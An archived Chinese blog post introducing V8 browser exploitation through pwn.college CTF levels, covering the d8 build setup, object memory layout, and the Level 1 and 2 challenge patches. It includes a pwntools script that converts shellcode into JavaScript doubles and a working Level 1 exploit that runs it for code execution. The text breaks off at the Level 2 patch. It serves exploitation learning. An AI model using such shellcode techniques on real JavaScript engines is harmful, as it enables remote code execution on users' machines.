---
title: v8利用入门
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/12/08/%E8%AE%B0%E5%BD%95
published_at: '2025-12-07'
archived_at: '2027-01-01'
category: 04-vuln-research
tags: []
summary: 从pwn.college入门浏览器安全 | 0 | 前言总之 , 换个东西学一下了 :_( 这段时间想平复下心情 , 所以找了个难的方向了解 希望我不要什么都不擅长吧 | 1 | 简介v8V8是谷歌公司用C++编写的开源高性能JavaScript和WebAssembly引擎。
  它是Google Chrome浏览器和No...
license: 版权归原作者所有
content_hash: sha256:eeb983180f88267f5c785ef473524058b2b219da646bceb1d4d8e972fccbd1d9
---

> **原文标题**：v8利用入门
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/12/08/%E8%AE%B0%E5%BD%95>
> **发布日期**：2025-12-07 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**从pwn.college入门浏览器安全**

# | 0 | 前言

总之 , 换个东西学一下了 *:_(*

这段时间想平复下心情 , 所以找了个难的方向了解

希望我不要什么都不擅长吧

# | 1 | 简介

### v8

`V8`是谷歌公司用C++编写的开源高性能`JavaScript`和`WebAssembly引擎`。 它是Google Chrome浏览器和Node.js运行时的核心组成部分。 V8引擎的主要作用是将开发者编写的JavaScript代码编译成本地机器码，从而让计算机能够直接执行，极大地提升了代码的运行速度。

- **即时编译（JIT）：** V8引擎在执行JavaScript代码时，会将其编译成机器码，而不是逐行解释。这使得后续的执行速度更快。
- **垃圾回收机制：** V8能够自动管理内存，识别并回收不再使用的对象，帮助开发者避免内存泄漏问题。
- **跨平台能力：** V8可以在多种操作系统和处理器架构上运行，包括Windows、macOS、Linux以及x64、IA-32和ARM处理器。[[1](https://www.google.com/url?sa=E&q=https://vertexaisearch.cloud.google.com/grounding-api-redirect/AUZIYQGwUIXWdZnZZmoUwFLDgWbUrF2uBpUwxbk0maY7Sw3YkwA36qMmHrj6k4ZZIkct9-di6NOFq1oyOie31WTUYVYcNeonsS7O4ZOW)]
- **可嵌入性：** V8引擎可以轻松地嵌入到任何C++应用程序中，为其提供JavaScript脚本执行能力。[[1](https://www.google.com/url?sa=E&q=https://vertexaisearch.cloud.google.com/grounding-api-redirect/AUZIYQGwUIXWdZnZZmoUwFLDgWbUrF2uBpUwxbk0maY7Sw3YkwA36qMmHrj6k4ZZIkct9-di6NOFq1oyOie31WTUYVYcNeonsS7O4ZOW)]

### d8

简单来说，**d8 是V8引擎自带的一个极简的命令行工具和调试外壳**。当开发者编译V8源代码后，就会生成这个 d8 可执行文件。 它并不是一个独立的JavaScript引擎，而是一个轻量级的封装，让开发者可以不依赖于Chrome浏览器或Node.js等宿主环境，直接与V8引擎进行交互。

- **本地运行JavaScript文件**：可以直接使用 d8 来执行一个 .js 文件。
- **调试V8引擎**：开发者可以通过 d8 来测试对V8源码所做的修改。
- **性能分析与探索**：配合不同的命令行标志，d8 可以输出V8在执行过程中的各种内部信息，如字节码、优化后的代码等。
- **漏洞利用研究**：在V8漏洞分析和利用代码的编写和测试中，d8 是一个核心工具。

# | 2 | 环境搭建

### 下载`depot_tools`

```
git clone https://chromium.googlesource.com/chromium/tools/depot_tools.git
echo 'export PATH="$HOME/depot_tools:$PATH"' >> ~/.bashrc
source ~/.bashrc
```

#### 🧰 depot_tools 里有什么？

- **gclient**：用来同步、管理 Chromium/V8 那种多仓库巨型代码树
- **fetch**：一条命令把整套工程源码拉下来
- **gn**：Chromium/V8 的构建配置工具
- **ninja**：高效构建系统
- 一些自动化脚本（如 hooks、git 补丁命令等）

### 拉取源码

```
mkdir ~/v8-dev
cd ~/v8-dev
fetch v8
```

创建工作目录 , 并拉取v8源码(相当耗时)

以上两个步骤只需要执行一次即可

#### 题目环境搭建

每次题目会下发的重要附件为

- v8源码的git版本
- patch文件

在v8的工作目录中执行以下指令

```
git reset --hard <hash>  # 强制切到题目要求的版本
gclient sync -D          # 强制同步所有子仓库
git apply < ./patch      # 应用题目提供的补丁（patch）
gn gen out/release       # 生成构建配置，准备编译环境
```

然后修改`./out/release/args.gn`中的配置文件

```
# Set build arguments here. See `gn help buildargs`.
is_component_build = false
is_debug = false
target_cpu = "x64"
v8_enable_sandbox = false
v8_enable_backtrace = true
v8_enable_disassembler = true
v8_enable_object_print = true
dcheck_always_on = false
use_goma = false
v8_code_pointer_sandboxing = false
```

#### 编译d8

```
autoninja -C out/release d8
```

这个过程同样耗时,会生成一个可以用于执行js脚本的v8引擎,同时加入了我们打入的补丁

此时我们便可以进行exp脚本的执行与调试 :

`gdb调试`

```
gdb --args ./out/release/d8 --allow-natives-syntax ./exp.js
```

`直接运行`

```
./out/release/d8 --allow-natives-syntax ./exp.js
```

##### 🌙 **`--allow-natives-syntax` 是什么？为什么在 V8 利用里必开？**

这个参数是 **让你能在 JS 里调用 V8 的内部原生函数（natives）**
也就是那些以 `%` 开头的内部调试 / 优化 / JIT 控制函数。

比如：

```
%DebugPrint(obj)              #打印出JavaScript对象在V8内存中的底层表示
%DebugPrint(1)                #打印出JavaScript小数在V8内存中的底层表示
%SystemBreak()                #当V8执行到这个函数时，会立即触发一个调试中断，使整个进程暂停(相当于gdb.attach(io))
%OptimizeFunctionOnNextCall(f)#强制V8的JIT编译器在下一次调用函数 f 时，立即对其进行优化
%GetProperty(obj, key)        #检查一个对象是否在使用“快属性”模式
```

这些函数在正常 JavaScript 环境中是 **完全禁止的**，
 因为它们能：

- 打印堆对象内部结构
- 强行触发优化或反优化
- 访问内部 Map、ElementsKind
- 调整 inline cache 行为
- 触发断点或 crash
- 绕过 JS 层的一些安全检查

# | 3 | 基础知识

**标记指针** : 在js中 , 只存在两种类型 : `数字`与`对象`

- 对于数字 , 将其左移1位 , 使其LSB标记为0
- 对于对象 , 由于堆块向0x10对其 , 直接将其LSB标记为1

**压缩指针** : 由于所有对象都被v8存放在一个`cage`中,高32位相同,所以表示不用的指针只需要用低32位区分就可以了

### 对象内存分布

1. ### 数组

   ```
   DebugPrint: 0x367c00042c65: [JSArray]
    - map: 0x367c001cafa5 <Map[16](PACKED_SMI_ELEMENTS)> [FastProperties]
    - prototype: 0x367c001cb219 <JSArray[0]>
    - elements: 0x367c001d3695 <FixedArray[4]> [PACKED_SMI_ELEMENTS (COW)]
    - length: 4
    - properties: 0x367c00000725 <FixedArray[0]>
    - All own properties (excluding elements): {
       0x367c00000d99: [String] in ReadOnlySpace: #length: 0x367c00025fd9 <AccessorInfo name= 0x367c00000d99 <String[6]: #length>, data= 0x367c00000069 <undefined>> (const accessor descriptor, attrs: [W__]), location: descriptor
    }
    - elements: 0x367c001d3695 <FixedArray[4]> {
            0-3: 10
    }
   0x367c001cafa5: [Map] in OldSpace
    - map: 0x367c001c0261 <MetaMap (0x367c001c02b1 <NativeContext[295]>)>
    - type: JS_ARRAY_TYPE
    - instance size: 16
    - inobject properties: 0
    - unused property fields: 0
    - elements kind: PACKED_SMI_ELEMENTS
    - enum length: invalid
    - back pointer: 0x367c00000069 <undefined>
    - prototype_validity cell: 0x367c00000a89 <Cell value= 1>
    - instance descriptors #1: 0x367c001cb831 <DescriptorArray[1]>
    - transitions #1: 0x367c001cb84d <TransitionArray[4]>
      Transition array #1:
        0x367c00000e5d <Symbol: (elements_transition_symbol)>: (transition to HOLEY_SMI_ELEMENTS) -> 0x367c001cb865 <Map[16](HOLEY_SMI_ELEMENTS)>
    - prototype: 0x367c001cb219 <JSArray[0]>
    - constructor: 0x367c001caf11 <JSFunction Array (sfi = 0x367c0002b3a9)>
    - dependent code: 0x367c00000735 <Other heap object (WEAK_ARRAY_LIST_TYPE)>
    - construction counter: 0
   ```

   在内存中的分布可以发现, 由四个成员组成

   ```
   pwndbg> x/wx 0x367c00042c64
   0x367c00042c64:	0x001cafa5(map)
   pwndbg>
   0x367c00042c68:	0x00000725(properties)
   pwndbg>
   0x367c00042c6c:	0x001d3695(elements)
   pwndbg>
   0x367c00042c70:	0x00000008(lenth)
   ```

   其中指针和小数都被`LSB`标记

   #### 1

   在map中

   ```
   0x367c001cafa5: [Map] in OldSpace
    - map: 0x367c001c0261 <MetaMap (0x367c001c02b1 <NativeContext[295]>)>
    - type: JS_ARRAY_TYPE
    - instance size: 16
    - inobject properties: 0
    - unused property fields: 0
    - elements kind: PACKED_SMI_ELEMENTS
    - enum length: invalid
    - back pointer: 0x367c00000069 <undefined>
    - prototype_validity cell: 0x367c00000a89 <Cell value= 1>
    - instance descriptors #1: 0x367c001cb831 <DescriptorArray[1]>
    - transitions #1: 0x367c001cb84d <TransitionArray[4]>
      Transition array #1:
        0x367c00000e5d <Symbol: (elements_transition_symbol)>: (transition to HOLEY_SMI_ELEMENTS) -> 0x367c001cb865 <Map[16](HOLEY_SMI_ELEMENTS)>
    - prototype: 0x367c001cb219 <JSArray[0]>
    - constructor: 0x367c001caf11 <JSFunction Array (sfi = 0x367c0002b3a9)>
    - dependent code: 0x367c00000735 <Other heap object (WEAK_ARRAY_LIST_TYPE)>
    - construction counter: 0
   ```

   对于的虚拟内存

   ```
   Memory Address    Value (Hex)     Meaning (Compressed Pointer / Data)
   --------------    -----------     -----------------------------------
   0x367c001cafa4:   0x001c0261  --> Map (MetaMap)
   0x367c001cafa8:   0x31040404  --> InstanceSize(16), Type(JS_ARRAY), ElementsKind
   0x367c001cafac:   0x01000844  --> BitFields (Flags)
   0x367c001cafb0:   0x0a0007ff  --> BitFields (EnumLength = Invalid)
   0x367c001cafb4:   0x001cb219  --> Prototype
   0x367c001cafb8:   0x001caf11  --> Constructor
   0x367c001cafbc:   0x001cb831  --> Instance Descriptors
   0x367c001cafc0:   0x00000735  --> Dependent Code
   0x367c001cafc4:   0x00000a89  --> Prototype Validity Cell
   0x367c001cafc8:   0x001cb84d  --> Transitions (or BackPointer)
   ```

   #### 2

   对于properties成员

   ```
   pwndbg> job 0x367c00000725
   0x367c00000725: [FixedArray] in ReadOnlySpace
    - map: 0x367c0000056d <Map(FIXED_ARRAY_TYPE)>
    - length: 0
   ```

   #### 3

   对于elements成员

   ```
   pwndbg> x/wx 0x367c001d3695-1
   0x367c001d3694:	0x0000065d
   pwndbg>
   0x367c001d3698:	0x00000008
   pwndbg>
   0x367c001d369c:	0x00000014
   pwndbg>
   0x367c001d36a0:	0x00000014
   pwndbg>
   0x367c001d36a4:	0x00000014
   pwndbg>
   0x367c001d36a8:	0x00000014
   pwndbg>
   0x367c001d36ac:	0x000010cd
   pwndbg>
   0x367c001d36b0:	0x00000000
   pwndbg> job 0x367c001d3695
   0x367c001d3695: [FixedArray] in OldSpace
    - map: 0x367c0000065d <Map(FIXED_ARRAY_TYPE)>
    - length: 4
            0-3: 10
   ```

   map用标记指针,lenth和members用小数存储

   可以看出来这是个存放了4个元素,每个元素都是0xa的整数数组
2. ### 函数对象

   ```
   pwndbg> job 0x64000042c49
   0x64000042c49: [Function]
    - map: 0x0640001c0a9d <Map[28](HOLEY_ELEMENTS)> [FastProperties]
    - prototype: 0x0640001c0951 <JSFunction (sfi = 0x64000141889)>
    - elements: 0x064000000725 <FixedArray[0]> [HOLEY_ELEMENTS]
    - function prototype: <no-prototype-slot>
    - shared_info: 0x0640001d3691 <SharedFunctionInfo a>
    - name: 0x064000002b09 <String[1]: #a>
    - builtin: CompileLazy
    - formal_parameter_count: 0
    - kind: ArrowFunction
    - context: 0x0640001d3721 <ScriptContext[4]>
    - code: 0x064000033331 <Code BUILTIN CompileLazy>
    - source code: () =>{return 12}
    - properties: 0x064000000725 <FixedArray[0]>
    - All own properties (excluding elements): {
       0x64000000d99: [String] in ReadOnlySpace: #length: 0x064000026099 <AccessorInfo name= 0x064000000d99 <String[6]: #length>, data= 0x064000000069 <undefined>> (const accessor descriptor, attrs: [__C]), location: descriptor
       0x64000000dc5: [String] in ReadOnlySpace: #name: 0x064000026079 <AccessorInfo name= 0x064000000dc5 <String[4]: #name>, data= 0x064000000069 <undefined>> (const accessor descriptor, attrs: [__C]), location: descriptor
    }
    - feedback vector: feedback metadata is not available in SFI
   ```
3. ### 3.Map相关

   我们知道,obj有map成员,这个成员也是个obj,那么它自己有也map成员…那这种递归存在多少层呢?

   ```
   [ 普通对象 (JSArray) ]
         | map 指针
         v
   [ 普通 Map (Map A) ]
         | map 指针
         v
   [ MetaMap (Map of Maps) ]  <--+
         | map                   |
         +-----------------------+ (指向自己)
   ```

   这个MetaMap存在所有map_obj中 , 而且它的压缩指针是写死的 , 我们不需要泄露任何地址便可以使用它

# | 4 | 常用函数

由于双浮点数和v8优秀的适配性,我们不得不引入这些函数

```javascript
var f64 = new Float64Array(1);
var u64 = new BigUint64Array(f64.buffer);
var u32 = new Uint32Array(f64.buffer);
//一堆转化来转化去的函数
function i2f(i){u64[0]=BigInt(i);return f64[0];}
function f2i(i){f64[0]=i;return u64[0];}
function u2f(low,hig){u32[0]=low;u32[1]=hig;return f64[0];}
function u2i(low,hig){u32[0]=low;u32[1]=hig;return u64[0];}
function f2l(i){f64[0]=i;return u32[0];}
function i2l(i){u64[0]=i;return u32[0];}
function f2h(i){f64[0]=i;return u32[1];}
function i2h(i){u64[0]=i;return u32[1];}
function bug(){%SystemBreak();}
function peek(obj){%DebugPrint(obj);}
function log(msg){console.log(msg);}
```

注意打远程时要把bug和peek注释掉

# | 5 | pwn.college

入门的话还是从 [pwn.college](https://pwn.college/quarterly-quiz/v8-exploitation) 开始比较好 , [**flyyy**](https://flyyy.top/2025/06/06/pwncollege/) 师傅强力推荐 , [Loora1N](https://loora1n.github.io/) 师傅写的也很不错

## Level 1

### 分析

完整的patch内容 , 只需要看有`+`的地方就可以了

```
diff --git a/src/builtins/builtins-array.cc b/src/builtins/builtins-array.cc
index ea45a7ada6b..c840e568152 100644
--- a/src/builtins/builtins-array.cc
+++ b/src/builtins/builtins-array.cc
@@ -24,6 +24,8 @@
 #include "src/objects/prototype.h"
 #include "src/objects/smi.h"

+extern "C" void *mmap(void *, unsigned long, int, int, int, int);
+
 namespace v8 {
 namespace internal {

@@ -407,6 +409,47 @@ BUILTIN(ArrayPush) {
   return *isolate->factory()->NewNumberFromUint((new_length));
 }

+BUILTIN(ArrayRun) {
+  HandleScope scope(isolate);
+  Factory *factory = isolate->factory();
+  Handle<Object> receiver = args.receiver();
+
+  if (!IsJSArray(*receiver) || !HasOnlySimpleReceiverElements(isolate, Cast<JSArray>(*receiver))) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("Nope")));
+  }
+
+  Handle<JSArray> array = Cast<JSArray>(receiver);
+  ElementsKind kind = array->GetElementsKind();
+
+  if (kind != PACKED_DOUBLE_ELEMENTS) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("Need array of double numbers")));
+  }
+
+  uint32_t length = static_cast<uint32_t>(Object::NumberValue(array->length()));
+  if (sizeof(double) * (uint64_t)length > 4096) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("array too long")));
+  }
+
+  // mmap(NULL, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
+  double *mem = (double *)mmap(NULL, 4096, 7, 0x22, -1, 0);
+  if (mem == (double *)-1) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("mmap failed")));
+  }
+
+  Handle<FixedDoubleArray> elements(Cast<FixedDoubleArray>(array->elements()), isolate);
+  FOR_WITH_HANDLE_SCOPE(isolate, uint32_t, i = 0, i, i < length, i++, {
+    double x = elements->get_scalar(i);
+    mem[i] = x;
+  });
+
+  ((void (*)())mem)();
+  return 0;
+}
+
 namespace {

 V8_WARN_UNUSED_RESULT Tagged<Object> GenericArrayPop(Isolate* isolate,
diff --git a/src/builtins/builtins-definitions.h b/src/builtins/builtins-definitions.h
index 78cbf8874ed..4f3d885cca7 100644
--- a/src/builtins/builtins-definitions.h
+++ b/src/builtins/builtins-definitions.h
@@ -421,6 +421,7 @@ namespace internal {
   TFJ(ArrayPrototypePop, kDontAdaptArgumentsSentinel)                          \
   /* ES6 #sec-array.prototype.push */                                          \
   CPP(ArrayPush)                                                               \
+  CPP(ArrayRun)                                                                \
   TFJ(ArrayPrototypePush, kDontAdaptArgumentsSentinel)                         \
   /* ES6 #sec-array.prototype.shift */                                         \
   CPP(ArrayShift)                                                              \
diff --git a/src/compiler/typer.cc b/src/compiler/typer.cc
index 9a346d134b9..58fd42e59a4 100644
--- a/src/compiler/typer.cc
+++ b/src/compiler/typer.cc
@@ -1937,6 +1937,8 @@ Type Typer::Visitor::JSCallTyper(Type fun, Typer* t) {
       return Type::Receiver();
     case Builtin::kArrayUnshift:
       return t->cache_->kPositiveSafeInteger;
+  case Builtin::kArrayRun:
+    return Type::Receiver();

     // ArrayBuffer functions.
     case Builtin::kArrayBufferIsView:
diff --git a/src/d8/d8.cc b/src/d8/d8.cc
index facf0d86d79..382c015bc48 100644
--- a/src/d8/d8.cc
+++ b/src/d8/d8.cc
@@ -3364,7 +3364,7 @@ Local<FunctionTemplate> Shell::CreateNodeTemplates(

 Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   Local<ObjectTemplate> global_template = ObjectTemplate::New(isolate);
-  global_template->Set(Symbol::GetToStringTag(isolate),
+/*  global_template->Set(Symbol::GetToStringTag(isolate),
                        String::NewFromUtf8Literal(isolate, "global"));
   global_template->Set(isolate, "version",
                        FunctionTemplate::New(isolate, Version));
@@ -3385,13 +3385,13 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   global_template->Set(isolate, "readline",
                        FunctionTemplate::New(isolate, ReadLine));
   global_template->Set(isolate, "load",
-                       FunctionTemplate::New(isolate, ExecuteFile));
+                       FunctionTemplate::New(isolate, ExecuteFile));*/
   global_template->Set(isolate, "setTimeout",
                        FunctionTemplate::New(isolate, SetTimeout));
   // Some Emscripten-generated code tries to call 'quit', which in turn would
   // call C's exit(). This would lead to memory leaks, because there is no way
   // we can terminate cleanly then, so we need a way to hide 'quit'.
-  if (!options.omit_quit) {
+/*  if (!options.omit_quit) {
     global_template->Set(isolate, "quit", FunctionTemplate::New(isolate, Quit));
   }
   global_template->Set(isolate, "testRunner",
@@ -3410,7 +3410,7 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   if (i::v8_flags.expose_async_hooks) {
     global_template->Set(isolate, "async_hooks",
                          Shell::CreateAsyncHookTemplate(isolate));
-  }
+  }*/

   return global_template;
 }
diff --git a/src/init/bootstrapper.cc b/src/init/bootstrapper.cc
index 48249695b7b..40a762c24c8 100644
--- a/src/init/bootstrapper.cc
+++ b/src/init/bootstrapper.cc
@@ -2533,6 +2533,8 @@ void Genesis::InitializeGlobal(Handle<JSGlobalObject> global_object,

     SimpleInstallFunction(isolate_, proto, "at", Builtin::kArrayPrototypeAt, 1,
                           true);
+    SimpleInstallFunction(isolate_, proto, "run",
+                          Builtin::kArrayRun, 0, false);
     SimpleInstallFunction(isolate_, proto, "concat",
                           Builtin::kArrayPrototypeConcat, 1, false);
     SimpleInstallFunction(isolate_, proto, "copyWithin",
```

主要为double_array增加了一个`run`方法

```
+BUILTIN(ArrayRun) {
+  HandleScope scope(isolate);
+  Factory *factory = isolate->factory();
+  Handle<Object> receiver = args.receiver();
+
+  if (!IsJSArray(*receiver) || !HasOnlySimpleReceiverElements(isolate, Cast<JSArray>(*receiver))) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("Nope")));
+  }
+
+  Handle<JSArray> array = Cast<JSArray>(receiver);
+  ElementsKind kind = array->GetElementsKind();
+
+  if (kind != PACKED_DOUBLE_ELEMENTS) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("Need array of double numbers")));
+  }
+
+  uint32_t length = static_cast<uint32_t>(Object::NumberValue(array->length()));
+  if (sizeof(double) * (uint64_t)length > 4096) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("array too long")));
+  }
+
+  // mmap(NULL, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
+  double *mem = (double *)mmap(NULL, 4096, 7, 0x22, -1, 0);
+  if (mem == (double *)-1) {
+    THROW_NEW_ERROR_RETURN_FAILURE(isolate, NewTypeError(MessageTemplate::kPlaceholderOnly,
+      factory->NewStringFromAsciiChecked("mmap failed")));
+  }
+
+  Handle<FixedDoubleArray> elements(Cast<FixedDoubleArray>(array->elements()), isolate);
+  FOR_WITH_HANDLE_SCOPE(isolate, uint32_t, i = 0, i, i < length, i++, {
+    double x = elements->get_scalar(i);
+    mem[i] = x;
+  });
+
+  ((void (*)())mem)();
+  return 0;
+}
```

可以使用c++的阅读方法大致理解这个方法的作用

总的来说就是一个v8版本的ret2shellcode

因为d8本质上也是个elf文件, 如果我们在d8的虚拟内存中执行shellcode, 使用x86的shellcode就可以了

```
zer00ne@zer00ne-VMware-Virtual-Platform:~/desktop/V8/src/v8/out/release$ file d8
d8: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[xxHash]=88d653a67130210a, not stripped
```

shellcode是由字节形成的 , 所以我们需要将shellcode的字节码转化为浮点数

可以使用一个py脚本

```
#!/usr/bin/env python3
from pwn import *
import struct
import sys

# 必须导入 shellcraft 模块，这样 eval() 才能找到它
from pwnlib.shellcraft import *

def main():
    # 检查是否提供了命令行参数
    if len(sys.argv) < 2:
        print(f"[-] 用法: python {sys.argv[0]} '<Python表达式>'")
        print(f"[*] 说明: 表达式必须是返回汇编代码字符串的Python代码。")
        print(f"[*] 示例 (shellcraft): python {sys.argv[0]} 'shellcraft.amd64.linux.sh()'")
        print(f"[*] 示例 (纯汇编):   python {sys.argv[0]} '\"mov rax, 1; ret\"'")
        sys.exit(1)

    # 设置架构
    context.arch = 'amd64'

    # 从命令行第一个参数获取Python表达式
    shellcode_expression = sys.argv[1]
    print(f"[+] 接收到的表达式:\n{shellcode_expression}\n")

    shellcode_asm = ''
    try:
        # 使用 eval() 执行字符串表达式，以生成汇编代码
        shellcode_asm = eval(shellcode_expression)
        print(f"[+] 表达式执行后生成的汇编代码:\n{shellcode_asm}")
    except Exception as e:
        print(f"[!] 表达式求值失败: {e}")
        print(f"[!] 请确保你的输入是有效的Python代码，并且返回一个字符串。")
        sys.exit(1)

    try:
        # 汇编生成的shellcode
        output = asm(shellcode_asm)
    except Exception as e:
        print(f"[!] 汇编失败: {e}")
        sys.exit(1)

#    print(f"\n[+] 汇编后的 Shellcode (hex): {output.hex()}")
    print(f"[+] Shellcode 长度: {len(output)} 字节")

    # 检查长度是否为8的倍数，如果不是，则用NOP指令填充
    if len(output) % 8 != 0:
        padding_len = 8 - (len(output) % 8)
        output += b'\x90' * padding_len
        print(f"[+] 使用 {padding_len} 字节的 NOP (\\x90) 进行填充")
        print(f"[+] 填充后的 Shellcode (hex): {output.hex()}")

    double_array = []
    # 每8个字节作为一个块进行处理
    for i in range(0, len(output), 8):
        chunk = output[i:i+8]
        # 将8字节的块直接解包为双精度浮点数
        double_val = struct.unpack('<d', chunk)[0]
        # 使用 repr() 来获取浮点数的精确字符串表示形式
        double_array.append(repr(double_val))

    # 格式化为JavaScript数组
    js_array = "var shellcode = [\n    " + ",\n    ".join(double_array) + "\n];"

    print("\n" + "="*40)
    print("JavaScript double 数组格式:")
    print("="*40)
    print(js_array)

if __name__ == '__main__':
    main()
```

直接在浮点数数组后对其使用run方法就可以rce了

### EXP

```
var shellcode = [
    2.820972645905851e-134,
    3.0758087950517603e+180,
    2.2354425876138794e+40,
    3.68572438550025e+180,
    1.054512194375715e-68,
    2.748715909248e-311
];
shellcode.run();
```

补 : pwncollege的rce目标是执行execve(“catflag”,0,0)

## Level 2

### 分析

完整patch如下

```
diff --git a/src/d8/d8.cc b/src/d8/d8.cc
index facf0d86d79..6b31fe2c371 100644
--- a/src/d8/d8.cc
+++ b/src/d8/d8.cc
@@ -1283,6 +1283,64 @@ struct ModuleResolutionData {

 }  // namespace

+void Shell::GetAddressOf(const v8::FunctionCallbackInfo<v8::Value>& info) {
+  v8::Isolate* isolate = info.GetIsolate();
+
+  if (info.Length() == 0) {
+    isolate->ThrowError("First argument must be provided");
+    return;
+  }
+
+  internal::Handle<internal::Object> arg = Utils::OpenHandle(*info[0]);
+  if (!IsHeapObject(*arg)) {
+    isolate->ThrowError("First argument must be a HeapObject");
+    return;
+  }
+  internal::Tagged<internal::HeapObject> obj = internal::Cast<internal::HeapObject>(*arg);
+
+  uint32_t address = static_cast<uint32_t>(obj->address());
+  info.GetReturnValue().Set(v8::Integer::NewFromUnsigned(isolate, address));
+}
+
+void Shell::ArbRead32(const v8::FunctionCallbackInfo<v8::Value>& info) {
+	Isolate *isolate = info.GetIsolate();
+	if (info.Length() != 1) {
+		isolate->ThrowError("Need exactly one argument");
+		return;
+	}
+	internal::Handle<internal::Object> arg = Utils::OpenHandle(*info[0]);
+	if (!IsNumber(*arg)) {
+		isolate->ThrowError("Argument should be a number");
+		return;
+	}
+	internal::PtrComprCageBase cage_base = internal::GetPtrComprCageBase();
+	internal::Address base_addr = internal::V8HeapCompressionScheme::GetPtrComprCageBaseAddress(cage_base);
+	uint32_t addr = static_cast<uint32_t>(internal::Object::NumberValue(*arg));
+	uint64_t full_addr = base_addr + (uint64_t)addr;
+	uint32_t result = *(uint32_t *)full_addr;
+	info.GetReturnValue().Set(v8::Integer::NewFromUnsigned(isolate, result));
+}
+
+void Shell::ArbWrite32(const v8::FunctionCallbackInfo<v8::Value>& info) {
+	Isolate *isolate = info.GetIsolate();
+	if (info.Length() != 2) {
+		isolate->ThrowError("Need exactly 2 arguments");
+		return;
+	}
+	internal::Handle<internal::Object> arg1 = Utils::OpenHandle(*info[0]);
+	internal::Handle<internal::Object> arg2 = Utils::OpenHandle(*info[1]);
+	if (!IsNumber(*arg1) || !IsNumber(*arg2)) {
+		isolate->ThrowError("Arguments should be numbers");
+		return;
+	}
+	internal::PtrComprCageBase cage_base = internal::GetPtrComprCageBase();
+	internal::Address base_addr = internal::V8HeapCompressionScheme::GetPtrComprCageBaseAddress(cage_base);
+	uint32_t addr = static_cast<uint32_t>(internal::Object::NumberValue(*arg1));
+	uint32_t value = static_cast<uint32_t>(internal::Object::NumberValue(*arg2));
+	uint64_t full_addr = base_addr + (uint64_t)addr;
+	*(uint32_t *)full_addr = value;
+}
+
 void Shell::ModuleResolutionSuccessCallback(
     const FunctionCallbackInfo<Value>& info) {
   DCHECK(i::ValidateCallbackInfo(info));
@@ -3364,7 +3422,13 @@ Local<FunctionTemplate> Shell::CreateNodeTemplates(

 Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   Local<ObjectTemplate> global_template = ObjectTemplate::New(isolate);
-  global_template->Set(Symbol::GetToStringTag(isolate),
+  global_template->Set(isolate, "GetAddressOf",
+                       FunctionTemplate::New(isolate, GetAddressOf));
+  global_template->Set(isolate, "ArbRead32",
+                       FunctionTemplate::New(isolate, ArbRead32));
+  global_template->Set(isolate, "ArbWrite32",
+                       FunctionTemplate::New(isolate, ArbWrite32));
+/*  global_template->Set(Symbol::GetToStringTag(isolate),
                        String::NewFromUtf8Literal(isolate, "global"));
   global_template->Set(isolate, "version",
                        FunctionTemplate::New(isolate, Version));
@@ -3385,13 +3449,13 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   global_template->Set(isolate, "readline",
                        FunctionTemplate::New(isolate, ReadLine));
   global_template->Set(isolate, "load",
-                       FunctionTemplate::New(isolate, ExecuteFile));
+                       FunctionTemplate::New(isolate, ExecuteFile));*/
   global_template->Set(isolate, "setTimeout",
                        FunctionTemplate::New(isolate, SetTimeout));
   // Some Emscripten-generated code tries to call 'quit', which in turn would
   // call C's exit(). This would lead to memory leaks, because there is no way
   // we can terminate cleanly then, so we need a way to hide 'quit'.
-  if (!options.omit_quit) {
+/*  if (!options.omit_quit) {
     global_template->Set(isolate, "quit", FunctionTemplate::New(isolate, Quit));
   }
   global_template->Set(isolate, "testRunner",
@@ -3410,7 +3474,7 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   if (i::v8_flags.expose_async_hooks) {
     global_template->Set(isolate, "async_hooks",
                          Shell::CreateAsyncHookTemplate(isolate));
-  }
+  }*/

   return global_template;
 }
diff --git a/src/d8/d8.h b/src/d8/d8.h
index a19d4a0eae4..476675a7150 100644
--- a/src/d8/d8.h
+++ b/src/d8/d8.h
@@ -507,6 +507,9 @@ class Shell : public i::AllStatic {
   };
   enum class CodeType { kFileName, kString, kFunction, kInvalid, kNone };

+  static void GetAddressOf(const v8::FunctionCallbackInfo<v8::Value>& args);
+  static void ArbRead32(const v8::FunctionCallbackInfo<v8::Value>& args);
+  static void ArbWrite32(const v8::FunctionCallbackInfo<v8::Value>& args);
   static bool ExecuteString(Isolate* isolate, Local<String> source,
                             Local<String> name,
                             ReportExceptions report_exceptions,
